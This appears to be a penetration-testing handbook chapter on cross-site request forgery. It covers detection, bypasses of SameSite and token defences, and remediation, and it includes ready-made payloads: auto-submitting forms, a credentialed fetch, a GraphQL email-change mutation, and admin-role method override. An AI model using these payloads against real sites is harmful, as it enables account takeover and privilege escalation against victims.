# 04 — Cross-Site Request Forgery (CSRF)

> **Level:** Zero → Research · **Impact:** State change as the victim → email/password change → account takeover · **CWE-352** · **OWASP A01:2021 (Broken Access Control)**

---

## TL;DR

CSRF tricks a logged-in victim's browser into sending a request the attacker chose. The browser **automatically attaches ambient credentials** (cookies, HTTP auth, client certs, IP allowlists), so the server cannot tell the request was forged. The bug is **missing or weak request-origin proof** on a state-changing endpoint. Minimal proof: a harmless state change on your own account from another origin. Real impact: change the victim's email/2FA, transfer funds, or perform admin actions. Fix: per-session anti-CSRF tokens, `SameSite` cookies, `Origin`/`Referer` validation, and re-auth for sensitive actions. CORS does **not** prevent CSRF.

---

## 1. First principles

### 1.1 The broken trust boundary

HTTP cookies are attached by the **browser**, not by the page's JavaScript. When `victim.example` sets a session cookie, every request to `victim.example` from that browser includes it — regardless of which site initiated the request.

```
Victim is logged in at  https://app.example        (session cookie present)
Victim visits           https://evil.example       (attacker page)
evil.example submits    <form action="https://app.example/account/email" method="POST">
                          <input name="email" value="attacker@evil.example">
                        </form>
Browser sends           POST /account/email  Cookie: session=VICTIM
Server sees             a valid session cookie + a valid-looking request → changes email
```

The attacker cannot **read** the response (same-origin policy), but for CSRF they usually do not need to — the state change is the exploit. They can also **fire-and-forget** actions and observe the side effect (victim receives email, gets logged out, loses access).

### 1.2 Why it is still possible

- State-changing endpoints without any anti-CSRF token.
- Tokens that are **not validated**, validated only when present, or not tied to the user's session.
- Cookie-only double-submit tokens (attacker can set cookies for sibling subdomains / via cookie tossing).
- `SameSite=None` (required for cross-site embeds) or `Lax` with a **GET** state change (top-level navigation sends Lax cookies).
- Browsers send Lax cookies on top-level **GET** navigations (and Chrome's "Lax+POST" 2-minute window for newly set cookies).
- JSON endpoints that still parse `text/plain`, form-encoded bodies, or ignore `Content-Type`.
- Login CSRF: no session required — log the victim into the attacker's account.
- OAuth flows missing `state` → login CSRF / account linking attacks (see [14](14-auth-session-jwt-oauth-saml.md)).

### 1.3 What CSRF is not

- **Not prevented by CORS.** CORS restricts *reading* cross-origin responses; it does not stop a cross-origin form/fetch from *sending* a simple request. Misconfigured CORS makes it worse (read the response/CSRF token).
- **Not XSS.** XSS runs on the origin and can read tokens; CSRF only rides existing credentials.
- **Not SSRF.** CSRF uses the victim's browser; SSRF uses the server.

---

## 2. Where it lives

| Surface | Request | Why it matters |
|---|---|---|
| Email change | `POST /account/email` | → password reset to attacker → ATO |
| Password change | `POST /account/password` | ATO if no current-password check |
| MFA / 2FA | `POST /account/mfa/disable` | Removes second factor |
| Connected apps / OAuth grants | `POST /settings/connections` | Attach attacker account / revoke |
| Funds / orders / coupons | `POST /transfer`, `POST /orders` | Financial impact |
| Admin actions | `POST /admin/users/{id}/role` | Privilege escalation |
| Data deletion | `DELETE /account` | Destructive (avoid real users) |
| Login | `POST /login` | Login CSRF: victim enters data into attacker account |
| Registration / invite | `POST /register` | Spam, privilege onboarding |
| APIs using cookies | `POST /api/...` | Bearer tokens are immune; cookie auth is not |
| GraphQL | `POST /graphql` | Simple request if no custom headers / content-type enforced |

---

## 3. Detection ladder

### Level 0 — Recognize

- Cookie-based authentication (`Set-Cookie` session) and any state-changing endpoint.
- No CSRF token in forms, or token in a meta tag only, or a custom header (`X-Requested-With`, `X-CSRF-Token`) that could be added by the app.
- `Set-Cookie` without `SameSite` (browser default is Lax in modern browsers) or `SameSite=None`.

### Level 1 — Token inspection

For a representative state-changing request from your own session:

1. Does it include a token (body, header, hidden form field)? Remove it and resend → if accepted, token is optional/broken.
2. Change the token value → accepted? token not validated.
3. Use a token from your session A with session B → accepted? token not bound to session.
4. Does the token stay the same across sessions/logins? predictable/reused.
5. Is the token a cookie reflected in a header/field (double-submit)? Check whether you can set a cookie on the target's parent domain (subdomain/cookie tossing).

### Level 2 — Origin and SameSite behavior

- Remove `Origin` and `Referer` → accepted? (may be allowed for non-browser clients, but test).
- Set `Origin: https://$ATTACKER` → does the server reject?
- In a lab, serve an attacker page on a different origin/port and send a real form/fetch; observe whether cookies are sent (SameSite) and the action executes.
- Check `Set-Cookie` attributes: `SameSite=Lax` still sent on top-level GET; form POST cross-site not sent (modern browsers); `SameSite=None` requires `Secure` and third-party cookie policies may block it.

### Level 3 — Content-type and method behavior

- POST with `Content-Type: application/json` normally requires a CORS preflight (blocked from cross-origin without permissive CORS). But test:
  - `text/plain` with JSON body (simple request — no preflight),
  - `application/x-www-form-urlencoded` with JSON-looking body,
  - `multipart/form-data` (simple request),
  - method override parameters (`_method=PUT`),
  - GET endpoints that change state (top-level navigation sends Lax cookies).
- Test whether the endpoint accepts a body in a different content type than the UI sends.

### Level 4 — Edge cases

- GraphQL endpoints with form-encoded body (query in `query` param) and no custom headers.
- Login CSRF: log in as attacker account via forged request, then victim actions land in attacker account.
- OAuth: missing/weak `state`, account linking CSRF.
- `SameSite` bypass: Chrome's Lax+POST window (2 minutes after cookie set), or cookies without SameSite on older browsers.

---

## 4. Exploitation ladder

### 4.1 Minimal proof (safe)

Make one harmless, reversible state change on **your own account**, initiated from a different origin (your own attack server or a different port on localhost).

1. Create an HTML page on `http://localhost:8000/csrf-test.html` with a form posting to the lab target.
2. Log in to the lab target in another tab; visit the page.
3. Observe: the action executes (e.g., display name changes to a marker like `csrf-marker-7f3a`).
4. Revert the change.

Report: endpoint, method, token/origin/SameSite behavior, proof on own account.

### 4.2 Account takeover via email change

```
1. Victim logged in at app.example with cookie auth and no CSRF token.
2. Attacker page auto-submits POST /account/email with new_email=$ATTACKER.
3. Server changes victim's email (no password confirmation).
4. Attacker triggers password reset to $ATTACKER, receives token, resets password, logs in.
```

Some apps require the current password for email change — then look for MFA disable, connected accounts, API key generation, or admin actions instead.

### 4.3 Admin actions

CSRF against admin-only endpoints works if an admin visits the attacker page (or a stored-XSS/social-engineering vector on an internal site). Examples: create a new admin user, grant role, delete logs, approve payout, add a webhook/external integration that exfiltrates data. This is where CSRF chains to full compromise.

### 4.4 Login CSRF

No prior session needed:

```html
<form action="https://app.example/login" method="POST">
  <input name="username" value="attacker@evil.example">
  <input name="password" value="AttackerPass!">
</form>
```

The victim is logged into the attacker's account. Subsequent victim data (searches, uploaded documents, saved payment methods, private messages) may become visible to the attacker. Also useful for account-linking abuse.

### 4.5 OAuth and account linking CSRF

- **Missing `state`:** attacker initiates an OAuth flow with the attacker's provider account, captures the callback URL (`/oauth/callback?code=...`), and makes the victim visit it → victim's account is linked to the attacker's external identity (account takeover via login).
- **Account linking endpoint** without CSRF protection: link attacker's Google account to victim's logged-in session.
- See [14](14-auth-session-jwt-oauth-saml.md).

### 4.6 CSRF via XSS / CORS

- With XSS, you can read the CSRF token and call endpoints directly — CSRF protection is irrelevant.
- With permissive CORS + credentials, you can read the token from a cross-origin response and then send the request (though XSS/CORS alone are findings). See [05](05-cors.md).

---

## 5. Payloads and contexts

### 5.1 Classic auto-submitting form

```html
<body onload="document.forms[0].submit()">
  <form action="https://$HOST/account/email" method="POST">
    <input type="hidden" name="email" value="attacker@$ATTACKER">
    <input type="hidden" name="csrf_token" value="">
  </form>
</body>
```

### 5.2 GET state change (works with SameSite=Lax on top-level navigation)

```html
<img src="https://$HOST/account/email?email=attacker@$ATTACKER">   <!-- no top-level nav; Lax cookie not sent -->
<script>location = "https://$HOST/account/email?email=attacker@$ATTACKER";</script>  <!-- top-level GET: Lax cookie sent -->
```

### 5.3 JSON / API endpoint

If the endpoint parses JSON regardless of Content-Type, use a simple request with `text/plain` (no preflight):

```html
<script>
fetch("https://$HOST/api/account/email", {
  method: "POST",
  mode: "no-cors",
  credentials: "include",
  headers: {"Content-Type": "text/plain"},
  body: JSON.stringify({email: "attacker@$ATTACKER"})
});
</script>
```

Or a form with JSON in a single field, or `enctype="text/plain"` tricks. If the server insists on `application/json` and validates Content-Type, cross-origin browser CSRF is blocked by preflight unless CORS allows it — check CORS ([05](05-cors.md)).

### 5.4 Form-encoded / multipart

```html
<form action="https://$HOST/api/account/email" method="POST" enctype="application/x-www-form-urlencoded">
  <input name="email" value="attacker@$ATTACKER">
</form>
```

Multipart is a simple request too; use `enctype="multipart/form-data"` with a file/text field.

### 5.5 Method override

```html
<form action="https://$HOST/api/users/1041?_method=PUT" method="POST">
  <input name="role" value="admin">
</form>
```

Frameworks (Laravel, Rails, Express `method-override`) may honor `_method`, `X-HTTP-Method-Override` (some allow query param), while auth checks are applied to POST.

### 5.6 GraphQL

```html
<form action="https://$HOST/graphql" method="POST">
  <input name="query" value="mutation { updateEmail(email: &quot;attacker@$ATTACKER&quot;) { ok } }">
</form>
```

If the GraphQL endpoint accepts `application/x-www-form-urlencoded` or `text/plain` and cookie auth, CSRF applies. If it requires `application/json` + custom header, it may be protected by accident (preflight).

---

## 6. Bypass matrix

| Defense | What it blocks | Bypass idea | Example |
|---|---|---|---|
| CSRF token validated | Forged requests without token | Token not tied to session; remove token; token from own session; predict/encode | Send A's token with B's cookie |
| Token only if present | Requests that include no token | Omit token entirely; strip field via duplicate params | Remove `csrf_token` from body |
| Double-submit cookie | Attacker cannot read/set victim cookie | Cookie tossing from sibling subdomain, subdomain XSS, HTTP header injection | Set `csrf=attackerValue` via `*.example` |
| `SameSite=Strict` | Cross-site requests | `SameSite` is site-scoped, not origin-scoped: sibling subdomains and any same-site XSS still send the cookie; top-level cross-site requests remain blocked | — |
| `SameSite=Lax` | Cross-site POST | Top-level GET state changes; Lax+POST 2-minute window (Chrome); older browsers | `<script>location=...GET...</script>` |
| `SameSite=None` | Nothing (intended for embeds) | Third-party cookie blocking varies by browser; test in scope | Cross-site fetch with credentials |
| `Origin`/`Referer` check | Cross-origin requests | Missing header allowed; `null` origin (sandboxed iframe, data:, redirects); parsing bugs; userinfo | `<iframe sandbox srcdoc=...>` sends `Origin: null` |
| Custom header (`X-Requested-With`) | Simple HTML-form CSRF | CORS misconfig that allows the header/origin; endpoints that don't enforce the header on JSON/`text/plain` bodies; legacy Flash `crossdomain.xml` | `text/plain` body |
| JSON Content-Type required | Form-based CSRF | CORS misconfig allows `application/json`; content-type confusion | See [05](05-cors.md) |
| Origin allowlist regex | Attacker origins | `evil.$TARGET`, `$TARGET.evil`, subdomain takeover, missing anchor | Check regex in CORS/Referer config |
| Re-auth / password confirm | Sensitive changes | Find another action without re-auth; XSS; token theft | MFA disable endpoint |

---

## 7. Blind, OAuth, and edge cases

- **Blind CSRF:** the attacker cannot read the response, but can infer success via side channels (email received, state visible from another account, timing, victim's next action).
- **Sandboxed iframe / `data:`/`blob:` origins:** may send `Origin: null`; an allowlist containing `null` is dangerous.
- **Cookies set without SameSite on legacy browsers** behave like `None`.
- **Session fixation + login CSRF:** force victim into attacker's session, then wait for victim to add data.
- **CSRF token leakage:** tokens in URLs (Referer leak to third parties), in GET responses cached, or in JS accessible across subdomains.
- **Service workers / caching** can replay requests; not core CSRF but consider.
- **Mobile apps / non-browser clients** are not CSRF victims (no ambient browser cookies); if they use cookie jars, different threat model.

---

## 8. Chains

| CSRF target | Chain | Impact |
|---|---|---|
| Email change | → password reset to attacker | Account takeover |
| 2FA disable | → password login without second factor | ATO |
| Connected OAuth app | → link attacker's IdP | Persistent ATO |
| Admin user creation | → log in as new admin | Full app compromise |
| Funds transfer / order | → financial loss | Business impact |
| Login CSRF | → victim data enters attacker account | Data theft |
| Webhook / integration URL | → exfiltrate future events | Data breach |

See [chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md) (CSRF token read via XSS) and [chains/08-auth-bypass-to-admin.md](../chains/08-auth-bypass-to-admin.md).

---

## 9. Real-world patterns

1. **Email-change CSRF is a classic ATO.** Many apps require password for email change; then test MFA disable, social-login linking, API key creation.
2. **API endpoints often skip CSRF because they were designed for bearer tokens** — but if they also accept cookie sessions, CSRF applies.
3. **Token present but not enforced:** hidden field exists in UI, backend accepts requests without it. Always remove the token.
4. **GET endpoints that change state** are still common (`/unsubscribe?token=`, `/delete?id=`) — Lax cookies are sent on top-level navigation.
5. **OAuth `state` missing** is CSRF-class; see [14](14-auth-session-jwt-oauth-saml.md).
6. **SameSite is not a complete fix**: it reduces classic CSRF but does not cover GET state changes (Lax), subdomain/XSS (same-site), or older browsers; tokens are still needed.

---

## 10. Tooling

- **Burp Suite:** Proxy history → right-click request → Engagement tools → **Generate CSRF PoC** (creates auto-submitting HTML). Review/edit `Content-Type`/body.
- **Browser devtools / local server:** host PoC on a different origin (e.g., `python3 -m http.server 8000`) in your lab.
- **Burp Collaborator/own domain:** for blind side effects (e.g., email link).
- **Semi-automated scanners:** they flag missing tokens heuristically; verify manually (token may be in header, or SameSite might be sufficient in context).
- **curl** for token/origin/SameSite behavior tests with and without `Origin`.

```bash
# Compare with/without origin and with/without token (own account, lab)
curl -s -o /dev/null -w '%{http_code}\n' -X POST "https://$TARGET/account/email" \
  -H "Cookie: session=$TOKEN" -H "Origin: https://$ATTACKER" \
  --data "email=attacker@$ATTACKER&csrf_token="
```

---

## 11. Remediation

### Primary

1. **Synchronizer token pattern:** unpredictable per-session (or per-request) token sent in a non-cookie channel (hidden field/custom header), validated server-side and bound to the session/user and action if sensitive.
2. **SameSite cookies:** `SameSite=Lax` or `Strict` with `Secure`, `HttpOnly`, `__Host-` prefix where possible. Use `None` only for flows that truly need cross-site cookies and compensate with tokens.
3. **Origin / Referer validation:** reject state-changing requests whose `Origin` (fallback `Referer`) is not an exact-match allowed origin. Handle missing headers for non-browser clients explicitly (e.g., API auth).
4. **Avoid GET for state changes**; use POST/PUT/PATCH/DELETE.
5. **Re-authentication / step-up** (current password, MFA) for email change, password change, MFA disable, API key creation.

### Defense in depth

- Require custom headers (e.g., `X-CSRF-Token`) + JSON Content-Type for APIs; enforce strict CORS.
- Double-submit signed tokens (HMAC) if stateless required; validate the cookie isn't attacker-controlled (signature + `__Host-`).
- OAuth: `state` bound to user session, PKCE; exact `redirect_uri`; validate `Origin`.
- Login CSRF: token on login form too; avoid auto-login via cross-site flows.
- Monitor for missing Origin and token failures; alert on cross-origin attempts to sensitive endpoints.
- Security headers: `SameSite`, `Content-Security-Policy`, `frame-ancestors` (clickjacking adjacent).

---

## 12. Checklist

- [ ] Identified cookie auth and all state-changing endpoints (incl. APIs/GraphQL)
- [ ] Tested without token, invalid token, another session's token, same token across sessions
- [ ] Tested GET state changes + cagey top-level navigation (Lax)
- [ ] Inspected Set-Cookie `SameSite`/`Secure`/`HttpOnly`; tested cross-site send behavior in lab
- [ ] Tested Origin/Referer absent, `$ATTACKER`, `null`, malformed, regex bypasses
- [ ] Tested content-type switching (text/plain, form, multipart, JSON) and method override
- [ ] Tested login CSRF, OAuth state/account linking, MFA disable, email change
- [ ] Minimal proof on own account; reversible; cleaned up
- [ ] No destructive or third-party actions attempted
- [ ] Report includes attack preconditions, proof, impact, remediation

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — CSRF labs (no defenses; token validation depends on token being present; token not tied to session; cookie SameSite Lax bypass via method override; Chrome Lax+POST).
- **OWASP Juice Shop**, **DVWA**, **bWAPP**, **WebGoat** — CSRF lessons.
- OWASP CSRF Prevention Cheat Sheet; OWASP WSTG-SESS-05; OWASP Top 10 A01.
- PortSwigger Research: "Login CSRF", "Bypassing SameSite", "OAuth state bypass".
- Browser docs: SameSite cookies, Chrome Lax+POST, third-party cookie changes.

**Next:** [05 CORS](05-cors.md) · [14 Auth, sessions, JWT, OAuth, SAML](14-auth-session-jwt-oauth-saml.md) · [Chains: XSS → ATO](../chains/02-xss-to-account-takeover.md) · [Checklist: auth](../checklists/auth.md)
